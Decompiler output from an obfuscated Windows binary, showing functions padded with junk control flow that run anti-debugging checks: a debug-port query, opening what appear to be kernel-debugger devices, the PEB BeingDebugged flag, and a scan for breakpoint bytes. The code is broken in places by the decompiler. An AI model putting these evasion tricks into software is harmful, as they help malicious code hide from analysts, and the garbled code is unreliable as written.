// WARNING: Removing unreachable block (ram,0x00420626)
// WARNING: Removing unreachable block (ram,0x004205fe)
// WARNING: Removing unreachable block (ram,0x00420572)
// WARNING: Removing unreachable block (ram,0x004204f4)
// WARNING: Removing unreachable block (ram,0x004204fc)
// WARNING: Removing unreachable block (ram,0x004204e6)
// WARNING: Removing unreachable block (ram,0x004204e7)
// WARNING: Removing unreachable block (ram,0x00420558)
// WARNING: Removing unreachable block (ram,0x00420580)
// WARNING: Removing unreachable block (ram,0x0042060c)
// WARNING: Removing unreachable block (ram,0x00420634)
// WARNING: Removing unreachable block (ram,0x004207c9)
// WARNING: Removing unreachable block (ram,0x004207f1)
// WARNING: Removing unreachable block (ram,0x004208b1)
// WARNING: Removing unreachable block (ram,0x0042096c)
// WARNING: Removing unreachable block (ram,0x004209b4)
// WARNING: Removing unreachable block (ram,0x00420a32)
// WARNING: Removing unreachable block (ram,0x00420a7a)
// WARNING: Removing unreachable block (ram,0x00420b59)
// WARNING: Removing unreachable block (ram,0x00420ba6)
// WARNING: Removing unreachable block (ram,0x00420c20)
// WARNING: Removing unreachable block (ram,0x00420bf5)
// WARNING: Removing unreachable block (ram,0x00420c28)
// WARNING: Removing unreachable block (ram,0x00420c48)
// WARNING: Removing unreachable block (ram,0x00420d90)
// WARNING: Removing unreachable block (ram,0x00420dbe)
// WARNING: Removing unreachable block (ram,0x00420e69)
// WARNING: Removing unreachable block (ram,0x00420ec2)
// WARNING: Removing unreachable block (ram,0x00420f2c)
// WARNING: Removing unreachable block (ram,0x00420f54)
// WARNING: Removing unreachable block (ram,0x00420fc6)
// WARNING: Removing unreachable block (ram,0x00420708)
// WARNING: Removing unreachable block (ram,0x004206ad)
// WARNING: Removing unreachable block (ram,0x00421000)
// WARNING: Removing unreachable block (ram,0x00420ffb)
// WARNING: Removing unreachable block (ram,0x00420cee)
// WARNING: Removing unreachable block (ram,0x00420cf3)
// WARNING: Removing unreachable block (ram,0x00420d23)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff2c : 0x0042080b
// WARNING: Removing unreachable block (ram,0x00420ee9)
// WARNING: Removing unreachable block (ram,0x00420df3)
// WARNING: Removing unreachable block (ram,0x00420cf9)
// WARNING: Removing unreachable block (ram,0x0042073d)
// WARNING: Removing unreachable block (ram,0x004205a7)
// WARNING: Removing unreachable block (ram,0x00420662)
// WARNING: Removing unreachable block (ram,0x004209db)
// WARNING: Removing unreachable block (ram,0x00420bcd)
// WARNING: Removing unreachable block (ram,0x00420d58)
// WARNING: Removing unreachable block (ram,0x00421006)
// WARNING: Removing unreachable block (ram,0x00420f14)
// WARNING: Removing unreachable block (ram,0x00420d86)
// WARNING: Removing unreachable block (ram,0x00420a00)
// WARNING: Removing unreachable block (ram,0x00420762)
// WARNING: Removing unreachable block (ram,0x00420687)
// WARNING: Removing unreachable block (ram,0x004205cc)
// WARNING: Removing unreachable block (ram,0x004205cf)
// WARNING: Removing unreachable block (ram,0x0042068a)
// WARNING: Removing unreachable block (ram,0x00420765)
// WARNING: Removing unreachable block (ram,0x00420a03)
// WARNING: Removing unreachable block (ram,0x00420d89)
// WARNING: Removing unreachable block (ram,0x00420f17)
// WARNING: Removing unreachable block (ram,0x00420d95)
// WARNING: Removing unreachable block (ram,0x00420603)
// WARNING: Removing unreachable block (ram,0x00420f23)
// WARNING: Removing unreachable block (ram,0x00420d9b)
// WARNING: Removing unreachable block (ram,0x00420609)
// WARNING: Removing unreachable block (ram,0x00420f29)
// WARNING: Removing unreachable block (ram,0x00420631)
// WARNING: Removing unreachable block (ram,0x00420f51)
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined4 __fastcall FUN_004204bf(uint param_1,undefined4 param_2)

{
  byte *pbVar1;
  uint uVar2;
  code *pcVar3;
  int *in_EAX;
  LPCSTR pCVar4;
  HMODULE pHVar5;
  FARPROC pFVar6;
  HANDLE pvVar7;
  undefined1 *puVar8;
  BOOL BVar9;
  undefined2 uVar10;
  byte extraout_CL;
  byte extraout_CL_00;
  byte extraout_CL_01;
  byte bVar11;
  byte bVar12;
  short unaff_DI;
  undefined2 in_SS;
  bool bVar13;
  bool bVar14;
  undefined1 uVar15;
  undefined8 uVar16;
  uint *in_stack_00000004;
  undefined4 uVar17;
  int *piVar18;
  undefined4 uVar19;
  code *local_d4;
  HANDLE local_cc;
  short local_ac;
  _OSVERSIONINFOA local_a0;
  int local_c;
  undefined2 local_8;
  
  if (&stack0xfffffffc < (undefined1 *)0xd4) goto LAB_004204eb_1;
  uVar15 = false;
  while (!(bool)uVar15) {
LAB_004204eb_1:
    uVar15 = true;
  }
  if (!(bool)uVar15) {
    in_EAX = (int *)&DAT_90870972;
    uVar15 = true;
  }
  if (!(bool)uVar15) {
    pcVar3 = (code *)swi(0x20);
    in_EAX = (int *)(*pcVar3)();
  }
  if (!(bool)uVar15) {
    uVar15 = true;
  }
  if (!(bool)uVar15) {
    pcVar3 = (code *)swi(0x20);
    in_EAX = (int *)(*pcVar3)();
  }
  bVar13 = false;
  if ((bool)uVar15) goto LAB_0042054f_1;
  while (bVar14 = false, bVar13) {
    bVar13 = (int *)*in_EAX < in_EAX || *in_EAX - (int)in_EAX == 0;
    *in_EAX = (*in_EAX - (int)in_EAX) + -1;
  }
  while (!bVar14) {
LAB_0042054f_1:
    bVar14 = true;
  }
  if (bVar14) goto LAB_00420577_1;
  bVar13 = false;
  while (!bVar13) {
LAB_00420577_1:
    bVar13 = true;
  }
  pCVar4 = FUN_0041b3c0(&DAT_00429648);
                    // WARNING: Bad instruction - Truncating control flow here
  if ((undefined1 *)0xfffffffb < &stack0xffffff20) goto LAB_004206b2_1;
  bVar13 = false;
  while (!bVar13) {
LAB_004206b2_1:
    bVar13 = true;
  }
  pHVar5 = GetModuleHandleA(pCVar4);
  if (pHVar5 != (HMODULE)0x0) {
    pCVar4 = FUN_0041b3c0(&DAT_00429658);
                    // WARNING: Bad instruction - Truncating control flow here
    if ((undefined1 *)0xfffffffb < &stack0xffffff20) goto LAB_0042070d_1;
    bVar13 = false;
    while (!bVar13) {
LAB_0042070d_1:
      bVar13 = true;
    }
    pFVar6 = GetProcAddress(pHVar5,pCVar4);
    bVar13 = false;
    if (pFVar6 != (FARPROC)0x0) {
      while (!bVar13) {
        bVar13 = true;
      }
      if (bVar13) goto LAB_004207e8_1;
      uVar15 = false;
      while (!(bool)uVar15) {
LAB_004207e8_1:
        uVar15 = true;
      }
      uVar19 = 4;
      piVar18 = &local_c;
      uVar17 = 7;
      pvVar7 = GetCurrentProcess();
      uVar16 = (*local_d4)(pvVar7,uVar17,piVar18,uVar19);
      if (!(bool)uVar15) {
        uVar15 = true;
      }
      bVar11 = extraout_CL;
      if (!(bool)uVar15) {
        pcVar3 = (code *)swi(0x20);
        uVar16 = (*pcVar3)();
        bVar11 = extraout_CL_00;
      }
      if (!(bool)uVar15) {
        uVar15 = true;
      }
      if (!(bool)uVar15) {
        pcVar3 = (code *)swi(0x20);
        uVar16 = (*pcVar3)();
        bVar11 = extraout_CL_01;
      }
      bVar13 = false;
      if (local_c == 0) {
        while (bVar14 = false, bVar13) {
          *(char *)uVar16 = *(char *)uVar16 + (char)uVar16;
          pbVar1 = (byte *)((int)((ulonglong)uVar16 >> 0x20) + 1);
          bVar12 = (byte)((ulonglong)uVar16 >> 0x28);
          bVar13 = CARRY1(*pbVar1,bVar12);
          *pbVar1 = *pbVar1 + bVar12;
        }
        while (!bVar14) {
          bVar14 = true;
        }
        bVar13 = false;
        if (bVar14) goto LAB_004208a8_1;
        while (uVar15 = false, bVar13) {
          pbVar1 = (byte *)segment(in_SS,(short)&stack0xfffffffc + unaff_DI + 0x172);
          bVar13 = CARRY1(*pbVar1,bVar11);
          *pbVar1 = *pbVar1 + bVar11;
        }
        while (!(bool)uVar15) {
LAB_004208a8_1:
          uVar15 = true;
        }
        local_ac = 0;
        if (!(bool)uVar15) {
          uVar15 = true;
        }
        if (!(bool)uVar15) {
          pcVar3 = (code *)swi(0x20);
          (*pcVar3)();
        }
        if (!(bool)uVar15) {
          uVar15 = true;
        }
        if (!(bool)uVar15) {
          pcVar3 = (code *)swi(0x20);
          (*pcVar3)();
        }
      }
    }
  }
  pCVar4 = FUN_0041b3c0(&DAT_004295e0);
  bVar13 = (undefined1 *)0xfffffffb < &stack0xffffff20;
  pHVar5 = GetModuleHandleA(pCVar4);
                    // WARNING: Bad instruction - Truncating control flow here
  if (bVar13) goto LAB_00420963_1;
  bVar13 = false;
  while (!bVar13) {
LAB_00420963_1:
    bVar13 = true;
  }
  uVar15 = false;
  if (pHVar5 != (HMODULE)0x0) {
    pCVar4 = FUN_0041b3c0(&DAT_00429620);
    if ((undefined1 *)0xfffffffb < &stack0xffffff20) goto LAB_004209ab_1;
    bVar13 = false;
    while (!bVar13) {
LAB_004209ab_1:
      bVar13 = true;
    }
    bVar13 = true;
    pFVar6 = GetProcAddress(pHVar5,pCVar4);
                    // WARNING: Bad instruction - Truncating control flow here
    if (bVar13) goto LAB_00420a29_1;
    bVar13 = false;
    while (!bVar13) {
LAB_00420a29_1:
      bVar13 = true;
    }
    uVar15 = false;
    if (pFVar6 != (FARPROC)0x0) {
      puVar8 = FUN_0041b3c0(&DAT_004295f0);
      if ((undefined1 *)0xfffffffb < &stack0xffffff20) goto LAB_00420a71_1;
      uVar15 = false;
      while (!(bool)uVar15) {
LAB_00420a71_1:
        uVar15 = true;
      }
      local_cc = (HANDLE)(*pFVar6)(puVar8,0xc0000000,3,0,3,0x80);
      if (!(bool)uVar15) {
        uVar15 = true;
      }
      if (!(bool)uVar15) {
        pcVar3 = (code *)swi(0x20);
        (*pcVar3)();
      }
      if (!(bool)uVar15) {
        uVar15 = true;
      }
      if (!(bool)uVar15) {
        pcVar3 = (code *)swi(0x20);
        (*pcVar3)();
      }
      uVar15 = local_cc != (HANDLE)0xffffffff;
      if (local_cc == (HANDLE)0xffffffff) {
        puVar8 = FUN_0041b3c0(&DAT_00429610);
                    // WARNING: Bad instruction - Truncating control flow here
        if ((undefined1 *)0xfffffffb < &stack0xffffff20) goto LAB_00420b50_1;
        bVar13 = false;
        while (!bVar13) {
LAB_00420b50_1:
          bVar13 = true;
        }
        local_cc = (HANDLE)(*pFVar6)(puVar8,0xc0000000,3,0,3);
        if (bVar13) goto LAB_00420b9d_1;
        bVar13 = false;
        while (!bVar13) {
LAB_00420b9d_1:
          bVar13 = true;
        }
        uVar15 = local_cc != (HANDLE)0xffffffff;
        if (local_cc != (HANDLE)0xffffffff) {
                    // WARNING: Bad instruction - Truncating control flow here
          CloseHandle(local_cc);
          if (!(bool)uVar15) {
            uVar15 = true;
          }
          if (!(bool)uVar15) {
            pcVar3 = (code *)swi(0x20);
            (*pcVar3)();
          }
          if ((bool)uVar15) goto LAB_00420c17_1;
          uVar15 = false;
          while (!(bool)uVar15) {
LAB_00420c17_1:
            uVar15 = true;
          }
        }
      }
      else {
        CloseHandle(local_cc);
      }
    }
  }
  if ((bool)uVar15) goto LAB_00420c3f_1;
  bVar13 = false;
  while (!bVar13) {
LAB_00420c3f_1:
    bVar13 = true;
  }
  bVar14 = true;
  local_a0.dwOSVersionInfoSize = 0x94;
  if (!bVar13) {
    bVar13 = true;
  }
  if (!bVar13) {
    pcVar3 = (code *)swi(0x20);
    (*pcVar3)();
  }
  BVar9 = GetVersionExA(&local_a0);
  bVar13 = false;
  if ((BVar9 != 0) && (bVar13 = local_a0.dwPlatformId < 2, local_a0.dwPlatformId == 2)) {
    bVar13 = false;
    while (!bVar13) {
      bVar13 = true;
    }
    bVar14 = false;
    bVar13 = true;
  }
  if (bVar13) goto LAB_00420dc3_1;
  bVar13 = false;
  while (!bVar13) {
LAB_00420dc3_1:
    bVar13 = true;
  }
  local_8 = 0;
  *in_stack_00000004 = *in_stack_00000004 & (uint)local_cc;
  if (local_cc != (HANDLE)0xffffffff) {
    local_8 = 1;
    if (local_cc != (HANDLE)0xffffffff) goto LAB_00420e6e_1;
    bVar13 = false;
    while (!bVar13) {
LAB_00420e6e_1:
      bVar13 = true;
    }
  }
  uVar10 = 0;
  if (bVar14) {
    *in_stack_00000004 = *in_stack_00000004 & 0xf3456732;
    bVar13 = false;
    while (!bVar13) {
      bVar13 = true;
    }
    if (bVar13) {
      uVar10 = (undefined2)((uint)in_stack_00000004 >> 0x10);
    }
    else {
      uVar10 = 36999;
    }
    local_8 = 1;
  }
  if (local_ac != 0) {
    uVar2 = *in_stack_00000004;
    *in_stack_00000004 = uVar2 & 0x53982fea;
    local_8 = 1;
    uVar10 = (undefined2)((uVar2 & 0x53982fea) >> 0x10);
  }
  return CONCAT22(uVar10,local_8);
}



// WARNING: Instruction at (ram,0x00421530) overlaps instruction at (ram,0x0042152f)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0042180a)
// WARNING: Removing unreachable block (ram,0x00421b78)
// WARNING: Removing unreachable block (ram,0x004218e2)
// WARNING: Removing unreachable block (ram,0x00421649)
// WARNING: Removing unreachable block (ram,0x00421641)
// WARNING: Removing unreachable block (ram,0x004211ce)
// WARNING: Removing unreachable block (ram,0x004211c6)
// WARNING: Removing unreachable block (ram,0x00421568)
// WARNING: Removing unreachable block (ram,0x00421880)
// WARNING: Removing unreachable block (ram,0x004218ea)
// WARNING: Removing unreachable block (ram,0x00421b80)
// WARNING: Removing unreachable block (ram,0x00421b8c)
// WARNING: Removing unreachable block (ram,0x00421b87)
// WARNING: Removing unreachable block (ram,0x00421167)
// WARNING: Removing unreachable block (ram,0x0042171a)
// WARNING: Removing unreachable block (ram,0x00421818)
// WARNING: Removing unreachable block (ram,0x00421bbd)
// WARNING: Removing unreachable block (ram,0x00421b95)
// WARNING: Removing unreachable block (ram,0x00421b1b)
// WARNING: Removing unreachable block (ram,0x00421af3)
// WARNING: Removing unreachable block (ram,0x00421a59)
// WARNING: Removing unreachable block (ram,0x00421a31)
// WARNING: Removing unreachable block (ram,0x004219cd)
// WARNING: Removing unreachable block (ram,0x004219a5)
// WARNING: Removing unreachable block (ram,0x00421919)
// WARNING: Removing unreachable block (ram,0x004218f6)
// WARNING: Removing unreachable block (ram,0x004218f1)
// WARNING: Removing unreachable block (ram,0x00421748)
// WARNING: Removing unreachable block (ram,0x004216ad)
// WARNING: Removing unreachable block (ram,0x004215aa)
// WARNING: Removing unreachable block (ram,0x004214ec)
// WARNING: Removing unreachable block (ram,0x00421415)
// WARNING: Removing unreachable block (ram,0x0042141d)
// WARNING: Removing unreachable block (ram,0x004213ea)
// WARNING: Removing unreachable block (ram,0x004213b5)
// WARNING: Removing unreachable block (ram,0x00421233)
// WARNING: Removing unreachable block (ram,0x0042120b)
// WARNING: Removing unreachable block (ram,0x004211f6)
// WARNING: Removing unreachable block (ram,0x0042118f)
// WARNING: Removing unreachable block (ram,0x004210d4)
// WARNING: Removing unreachable block (ram,0x004210ac)
// WARNING: Removing unreachable block (ram,0x004210b2)
// WARNING: Removing unreachable block (ram,0x004210c6)
// WARNING: Removing unreachable block (ram,0x00421159)
// WARNING: Removing unreachable block (ram,0x00421181)
// WARNING: Removing unreachable block (ram,0x004211f3)
// WARNING: Removing unreachable block (ram,0x004211fd)
// WARNING: Removing unreachable block (ram,0x00421225)
// WARNING: Removing unreachable block (ram,0x00421305)
// WARNING: Removing unreachable block (ram,0x0042133f)
// WARNING: Removing unreachable block (ram,0x004214de)
// WARNING: Removing unreachable block (ram,0x00421524)
// WARNING: Removing unreachable block (ram,0x004215e5)
// WARNING: Removing unreachable block (ram,0x00421693)
// WARNING: Removing unreachable block (ram,0x004216bb)
// WARNING: Removing unreachable block (ram,0x00421756)
// WARNING: Removing unreachable block (ram,0x0042188e)
// WARNING: Removing unreachable block (ram,0x004218ff)
// WARNING: Removing unreachable block (ram,0x004219b3)
// WARNING: Removing unreachable block (ram,0x004219db)
// WARNING: Removing unreachable block (ram,0x00421a3f)
// WARNING: Removing unreachable block (ram,0x00421a67)
// WARNING: Removing unreachable block (ram,0x00421b0d)
// WARNING: Removing unreachable block (ram,0x00421baf)
// WARNING: Removing unreachable block (ram,0x00421927)
// WARNING: Removing unreachable block (ram,0x00421728)
// WARNING: Removing unreachable block (ram,0x00421734)
// WARNING: Removing unreachable block (ram,0x00421407)
// WARNING: Removing unreachable block (ram,0x00421048)
// WARNING: Removing unreachable block (ram,0x00421bb4)
// WARNING: Removing unreachable block (ram,0x0042194e)
// WARNING: Removing unreachable block (ram,0x0042158d)
// WARNING: Removing unreachable block (ram,0x00421202)
// WARNING: Removing unreachable block (ram,0x0042106f)
// WARNING: Removing unreachable block (ram,0x004213a7)
// WARNING: Removing unreachable block (ram,0x00421590)
// WARNING: Removing unreachable block (ram,0x0042191e)
// WARNING: Removing unreachable block (ram,0x00421ae5)
// WARNING: Removing unreachable block (ram,0x00421b92)
// WARNING: Removing unreachable block (ram,0x00421532)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff48 : 0x00421826
// WARNING: Removing unreachable block (ram,0x00421be4)
// WARNING: Removing unreachable block (ram,0x00421a8e)
// WARNING: Removing unreachable block (ram,0x00421976)
// WARNING: Removing unreachable block (ram,0x00421924)
// WARNING: Removing unreachable block (ram,0x004218fc)
// WARNING: Removing unreachable block (ram,0x0042177d)
// WARNING: Removing unreachable block (ram,0x00421366)
// WARNING: Removing unreachable block (ram,0x00421208)
// WARNING: Removing unreachable block (ram,0x00421094)
// WARNING: Removing unreachable block (ram,0x00421097)
// WARNING: Removing unreachable block (ram,0x004210fb)
// WARNING: Removing unreachable block (ram,0x0042125a)
// WARNING: Removing unreachable block (ram,0x0042160c)
// WARNING: Removing unreachable block (ram,0x004218b5)
// WARNING: Removing unreachable block (ram,0x00421973)
// WARNING: Removing unreachable block (ram,0x00421a02)
// WARNING: Removing unreachable block (ram,0x00421b42)
// WARNING: Removing unreachable block (ram,0x00421bba)
// WARNING: Removing unreachable block (ram,0x0042159c)
// WARNING: Removing unreachable block (ram,0x004210a3)
// WARNING: Removing unreachable block (ram,0x0042109e)
// WARNING: Removing unreachable block (ram,0x00421ab3)
// WARNING: Removing unreachable block (ram,0x00421a27)
// WARNING: Removing unreachable block (ram,0x004217a5)
// WARNING: Removing unreachable block (ram,0x00421230)
// WARNING: Removing unreachable block (ram,0x00421120)
// WARNING: Removing unreachable block (ram,0x00421123)
// WARNING: Removing unreachable block (ram,0x004217a2)
// WARNING: Removing unreachable block (ram,0x004219aa)
// WARNING: Removing unreachable block (ram,0x00421a2a)
// WARNING: Removing unreachable block (ram,0x00421ab6)
// WARNING: Removing unreachable block (ram,0x00421a36)
// WARNING: Removing unreachable block (ram,0x0042115e)
// WARNING: Removing unreachable block (ram,0x004210a9)
// WARNING: Removing unreachable block (ram,0x004219b0)
// WARNING: Removing unreachable block (ram,0x00421aea)
// WARNING: Removing unreachable block (ram,0x00421a3c)
// WARNING: Removing unreachable block (ram,0x004219d8)
// WARNING: Removing unreachable block (ram,0x00421164)
// WARNING: Removing unreachable block (ram,0x004210d1)
// WARNING: Removing unreachable block (ram,0x00421af0)
// WARNING: Removing unreachable block (ram,0x00421a64)
// WARNING: Removing unreachable block (ram,0x0042118c)
// WARNING: Removing unreachable block (ram,0x00421b18)
// WARNING: Globals starting with '_' overlap smaller symbols at the same address
// WARNING: Restarted to delay deadcode elimination for space: stack

byte * __fastcall FUN_00421031(int param_1,int param_2)

{
  byte *pbVar1;
  code *pcVar2;
  bool bVar3;
  char *in_EAX;
  LPCSTR lpModuleName;
  undefined1 *puVar4;
  char *pcVar5;
  uint uVar6;
  uint *puVar7;
  undefined2 uVar8;
  byte bVar9;
  undefined4 extraout_EDX;
  int extraout_EDX_00;
  bool bVar10;
  bool bVar11;
  undefined1 uVar12;
  undefined8 uVar13;
  uint *in_stack_00000004;
  uint in_stack_ffffff48;
  char *local_b4;
  uint *local_ac;
  uint local_a8;
  _OSVERSIONINFOA local_a4;
  undefined2 local_10;
  char *local_c;
  uint local_8;
  
  if (&stack0xfffffffc < (undefined1 *)0xb4) goto LAB_0042103f_1;
  bVar10 = false;
  while (!bVar10) {
LAB_0042103f_1:
    bVar10 = true;
  }
  local_b4 = in_EAX;
  if (!bVar10) {
    local_b4 = &DAT_90870972;
  }
  local_8 = (uint)(*(char *)((int)ProcessEnvironmentBlock + 2) != '\0');
  if ((DAT_0042d5e8 == (HMODULE)0x0) || (DAT_0042d5ec == 0)) {
    lpModuleName = FUN_0041b3c0(&DAT_004295e0);
    bVar10 = (undefined1 *)0xfffffffb < &stack0xffffff44;
    DAT_0042d5e8 = GetModuleHandleA(lpModuleName);
    uVar13 = CONCAT44(extraout_EDX,DAT_0042d5e8);
    if (!bVar10) {
      bVar10 = true;
    }
    if (!bVar10) {
      pcVar2 = (code *)swi(0x20);
      uVar13 = (*pcVar2)();
    }
    param_2 = (int)((ulonglong)uVar13 >> 0x20);
    local_b4 = (char *)uVar13;
    bVar10 = false;
    if (DAT_0042d5e8 != (HMODULE)0x0) {
      _DAT_0042d4ec = DAT_0042d5e8;
      while (bVar11 = false, bVar10) {
        pbVar1 = (byte *)(param_2 + 1);
        bVar9 = (byte)((ulonglong)uVar13 >> 0x28);
        bVar10 = CARRY1(*pbVar1,bVar9);
        *pbVar1 = *pbVar1 + bVar9;
      }
      while (!bVar11) {
        bVar11 = true;
      }
      uVar13 = FUN_0041ac70((undefined4 *)&DAT_0042d4e8,(int *)&DAT_0042d4f0);
      puVar4 = (undefined1 *)uVar13;
      if ((undefined1 *)0xfffffff7 < &stack0xffffff40) goto LAB_00421336_1;
      bVar10 = false;
      while (!bVar10) {
LAB_00421336_1:
        bVar10 = true;
      }
      if (!bVar10) {
        puVar4 = &DAT_90870972;
      }
      uVar13 = CONCAT44((int)((ulonglong)uVar13 >> 0x20),puVar4);
      bVar10 = CARRY4((uint)DAT_0042d5e8,_DAT_0042d568);
      DAT_0042d5ec = (int)&DAT_0042d5e8->unused + _DAT_0042d568;
      uVar12 = !bVar10 || bVar10;
      if (bVar10 && !bVar10) {
        pcVar2 = (code *)swi(0x20);
        uVar13 = (*pcVar2)();
      }
      param_2 = (int)((ulonglong)uVar13 >> 0x20);
      local_b4 = (char *)uVar13;
      if ((bool)uVar12) goto LAB_004213ac_1;
      bVar10 = false;
      while (!bVar10) {
LAB_004213ac_1:
        bVar10 = true;
      }
      if (!bVar10) {
        local_b4 = &DAT_90870972;
      }
    }
  }
  local_a8 = 0xff;
  if ((DAT_0042d5e8 != (HMODULE)0x0) && (DAT_0042d5ec != 0)) {
    local_ac = (uint *)((int)&DAT_0042d5e8->unused + *(uint *)(DAT_0042d5ec + 0x1c));
                    // WARNING: Bad instruction - Truncating control flow here
    if (CARRY4((uint)DAT_0042d5e8,*(uint *)(DAT_0042d5ec + 0x1c))) goto LAB_0042140c_1;
    bVar10 = false;
    while (!bVar10) {
LAB_0042140c_1:
      bVar10 = true;
    }
    if (!bVar10) {
      bVar10 = true;
    }
    if (!bVar10) {
      pcVar2 = (code *)swi(0x20);
      (*pcVar2)();
    }
    local_a8 = 0;
    for (local_b4 = (char *)0x0; param_2 = DAT_0042d5ec, local_b4 < *(char **)(DAT_0042d5ec + 0x14);
        local_b4 = local_b4 + 1) {
      bVar10 = CARRY4((uint)DAT_0042d5e8,*local_ac);
      local_c = (char *)((int)&DAT_0042d5e8->unused + *local_ac);
      uVar12 = !bVar10 || bVar10;
      if (bVar10 && !bVar10) {
        pcVar2 = (code *)swi(0x20);
        (*pcVar2)();
      }
      if ((bool)uVar12) goto LAB_004214e3_1;
      bVar10 = false;
      while (!bVar10) {
LAB_004214e3_1:
        bVar10 = true;
      }
      if (*local_c == -0x34) {
        bVar10 = 0xfffffffe < local_a8;
        local_a8 = local_a8 + 1;
        if (bVar10) goto LAB_00421529_1;
        bVar10 = false;
        while (!bVar10) {
LAB_00421529_1:
          bVar10 = true;
        }
      }
      local_ac = local_ac + 1;
    }
  }
  bVar10 = false;
  while (!bVar10) {
    bVar10 = true;
  }
  if (!bVar10) {
    local_b4 = &DAT_90870972;
  }
  bVar3 = true;
  bVar11 = false;
  if (bVar10) goto LAB_004215dc_1;
  while (bVar10 = false, bVar11) {
    *local_b4 = *local_b4 + (char)local_b4;
    pbVar1 = (byte *)(param_2 + 1);
    bVar9 = (byte)((uint)param_2 >> 8);
    bVar11 = CARRY1(*pbVar1,bVar9);
    *pbVar1 = *pbVar1 + bVar9;
  }
  while (!bVar10) {
LAB_004215dc_1:
    bVar10 = true;
  }
  local_a4.dwOSVersionInfoSize = 0x94;
  pcVar5 = (char *)GetVersionExA(&local_a4);
  bVar10 = false;
  if ((pcVar5 != (char *)0x0) && (bVar10 = local_a4.dwPlatformId < 2, local_a4.dwPlatformId == 2)) {
    bVar10 = false;
    while (bVar11 = false, bVar10) {
      *pcVar5 = *pcVar5 + (char)pcVar5;
      pbVar1 = (byte *)(extraout_EDX_00 + 1);
      bVar9 = (byte)((uint)extraout_EDX_00 >> 8);
      bVar10 = CARRY1(*pbVar1,bVar9);
      *pbVar1 = *pbVar1 + bVar9;
    }
    while (!bVar11) {
      bVar11 = true;
    }
    if (bVar11) goto LAB_004216b2_1;
    uVar12 = false;
    while (!(bool)uVar12) {
LAB_004216b2_1:
      uVar12 = true;
    }
    bVar3 = false;
    if (!(bool)uVar12) {
      uVar12 = true;
    }
    if (!(bool)uVar12) {
      pcVar2 = (code *)swi(0x20);
      (*pcVar2)();
    }
    if (!(bool)uVar12) {
      uVar12 = true;
    }
    if (!(bool)uVar12) {
      pcVar2 = (code *)swi(0x20);
      (*pcVar2)();
    }
    if ((bool)uVar12) goto LAB_0042171f_1;
    bVar10 = false;
    while (!bVar10) {
LAB_0042171f_1:
      bVar10 = true;
    }
  }
  if (bVar10) goto LAB_0042174d_1;
  bVar10 = false;
  while (!bVar10) {
LAB_0042174d_1:
    bVar10 = true;
  }
  local_10 = 0;
  uVar6 = FUN_00420430(0x3c,(undefined4 *)0x0,0,(undefined4 *)&stack0xffffff48,4);
  puVar7 = in_stack_00000004;
  if ((uVar6 & 0xffff) == 0) {
    *in_stack_00000004 = *in_stack_00000004 & 0x2d325697;
    local_10 = 1;
    bVar10 = false;
    while (!bVar10) {
      bVar10 = true;
    }
    if (!bVar10) {
      puVar7 = (uint *)&DAT_90870972;
    }
  }
  else {
    *in_stack_00000004 = in_stack_ffffff48;
  }
  if (local_8 != 0) {
    puVar7 = (uint *)(*in_stack_00000004 & 0xfd356997);
    *in_stack_00000004 = (uint)puVar7;
    local_10 = 1;
  }
  uVar8 = (undefined2)((uint)puVar7 >> 0x10);
  if (bVar3) {
    *in_stack_00000004 = *in_stack_00000004 & 0x1145373a;
    bVar10 = false;
    while (!bVar10) {
      bVar10 = true;
    }
    puVar7 = in_stack_00000004;
    if (!bVar10) {
      puVar7 = (uint *)&DAT_90870972;
    }
    uVar8 = (undefined2)((uint)puVar7 >> 0x10);
    local_10 = 1;
  }
  if (local_a8 != 0) {
    *in_stack_00000004 = *in_stack_00000004 & 0x5185dade;
    uVar8 = (undefined2)((uint)in_stack_00000004 >> 0x10);
    local_10 = 1;
  }
  return (byte *)CONCAT22(uVar8,local_10);
}



// WARNING: Instruction at (ram,0x00422364) overlaps instruction at (ram,0x00422363)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x00421f8c)
// WARNING: Removing unreachable block (ram,0x00421c23)
// WARNING: Removing unreachable block (ram,0x004220d2)
// WARNING: Removing unreachable block (ram,0x00421f98)
// WARNING: Removing unreachable block (ram,0x00421f93)
// WARNING: Removing unreachable block (ram,0x00422366)
// WARNING: Removing unreachable block (ram,0x0042233e)
// WARNING: Removing unreachable block (ram,0x004222b2)
// WARNING: Removing unreachable block (ram,0x0042228a)
// WARNING: Removing unreachable block (ram,0x004221fb)
// WARNING: Removing unreachable block (ram,0x004221d3)
// WARNING: Removing unreachable block (ram,0x00422137)
// WARNING: Removing unreachable block (ram,0x00422101)
// WARNING: Removing unreachable block (ram,0x004220f7)
// WARNING: Removing unreachable block (ram,0x00422087)
// WARNING: Removing unreachable block (ram,0x0042205f)
// WARNING: Removing unreachable block (ram,0x00421fbb)
// WARNING: Removing unreachable block (ram,0x00421f9e)
// WARNING: Removing unreachable block (ram,0x00421f30)
// WARNING: Removing unreachable block (ram,0x00421ee5)
// WARNING: Removing unreachable block (ram,0x00421e46)
// WARNING: Removing unreachable block (ram,0x00421dc8)
// WARNING: Removing unreachable block (ram,0x00421dd0)
// WARNING: Removing unreachable block (ram,0x00421da0)
// WARNING: Removing unreachable block (ram,0x00421d06)
// WARNING: Removing unreachable block (ram,0x00421c88)
// WARNING: Removing unreachable block (ram,0x00421c53)
// WARNING: Removing unreachable block (ram,0x00421c57)
// WARNING: Removing unreachable block (ram,0x00421c7a)
// WARNING: Removing unreachable block (ram,0x00421cec)
// WARNING: Removing unreachable block (ram,0x00421d14)
// WARNING: Removing unreachable block (ram,0x00421dba)
// WARNING: Removing unreachable block (ram,0x00421dbb)
// WARNING: Removing unreachable block (ram,0x00421e2c)
// WARNING: Removing unreachable block (ram,0x00421e54)
// WARNING: Removing unreachable block (ram,0x00421ef3)
// WARNING: Removing unreachable block (ram,0x00421f84)
// WARNING: Removing unreachable block (ram,0x00421fa1)
// WARNING: Removing unreachable block (ram,0x00421fc9)
// WARNING: Removing unreachable block (ram,0x0042206d)
// WARNING: Removing unreachable block (ram,0x00422095)
// WARNING: Removing unreachable block (ram,0x004220fa)
// WARNING: Removing unreachable block (ram,0x0042210f)
// WARNING: Removing unreachable block (ram,0x004221c5)
// WARNING: Removing unreachable block (ram,0x004221ed)
// WARNING: Removing unreachable block (ram,0x0042227c)
// WARNING: Removing unreachable block (ram,0x004222a4)
// WARNING: Removing unreachable block (ram,0x00422330)
